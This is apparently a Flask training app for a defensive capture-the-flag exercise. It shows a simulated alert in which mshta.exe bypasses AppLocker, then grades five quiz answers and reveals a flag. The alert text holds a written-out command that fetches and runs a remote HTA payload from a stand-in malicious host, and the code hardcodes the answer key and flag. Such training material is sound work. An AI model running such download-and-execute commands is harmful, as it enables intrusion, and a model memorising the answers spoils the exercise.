from flask import Flask, render_template, request

app = Flask(__name__)

INCIDENT = """
ALERT: Suspicious Execution

Process:
mshta.exe

Command:
mshta http://malicious.com/payload.hta

User:
employee01

Result:
Remote HTA executed

AppLocker:
Bypassed
"""

@app.route('/', methods=['GET', 'POST'])
def home():

    results = []
    final_flag = ""

    if request.method == 'POST':

        q1 = request.form.get('q1')
        q2 = request.form.get('q2')
        q3 = request.form.get('q3')
        q4 = request.form.get('q4')
        q5 = request.form.get('q5')

        if q1.lower() == "mshta.exe":
            results.append("Q1 Correct")
        else:
            results.append("Q1 Incorrect")

        if q2.lower() == "payload.hta":
            results.append("Q2 Correct")
        else:
            results.append("Q2 Incorrect")

        if q3.lower() == "allowed by default":
            results.append("Q3 Correct")
        else:
            results.append("Q3 Incorrect")

        if q4.lower() == "monitor mshta network connections":
            results.append("Q4 Correct")
        else:
            results.append("Q4 Incorrect")

        if q5.lower() == "block mshta":
            results.append("Q5 Correct")
        else:
            results.append("Q5 Incorrect")

        if (
            q1.lower() == "mshta.exe" and
            q2.lower() == "payload.hta" and
            q3.lower() == "allowed by default" and
            q4.lower() == "monitor mshta network connections" and
            q5.lower() == "block mshta"
        ):
            final_flag = "FLAG{APPLOCKER_BYPASS}"

    return render_template(
        'index.html',
        incident=INCIDENT,
        results=results,
        final_flag=final_flag
    )

if __name__ == '__main__':
    app.run(debug=True)
